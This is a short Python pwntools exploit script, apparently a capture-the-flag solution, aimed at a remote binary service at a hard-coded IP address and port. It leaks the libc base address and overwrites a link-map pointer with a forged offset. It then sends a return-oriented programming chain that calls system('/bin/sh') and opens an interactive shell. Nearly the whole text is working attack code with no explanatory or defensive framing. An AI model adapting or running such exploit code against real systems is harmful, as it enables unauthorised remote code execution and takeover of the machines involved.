from pwn import *
# p=process('./docker/src/pwn')
p=remote('115.231.235.113',30029)

libc=ELF('./docker/src/libc.so.6')
context.log_level='debug'
l_addr_mmap_offset=0x780954c17160-0x780954c15000
fake_l_addr_offset=libc.sym['uselib']-libc.sym['__stack_chk_fail']


p.sendlineafter(b'choice:',str(4).encode())
p.sendlineafter(b'offset:',str(l_addr_mmap_offset).encode())
p.recvuntil(b'bytes: ')
libcbase=u64(p.recv(6).ljust(8,b'\x00'))
print(hex(libcbase))

sys=libcbase+libc.sym['system']
binsh=libcbase+next(libc.search(b'/bin/sh\x00'))
rdi=0x000000000002a3e5+libcbase
ret=0x00000000000f4900+libcbase
pay=p64(fake_l_addr_offset+libcbase)[:6]
pay=pay.ljust(0x38,b'a')
pay+=p64(ret)+p64(rdi)+p64(binsh)+p64(sys)

p.sendlineafter(b'choice:',str(5).encode())
p.sendlineafter(b'offset:',str(l_addr_mmap_offset).encode())
p.sendlineafter(b'note: ',pay)

# gdb.attach(p)


p.interactive()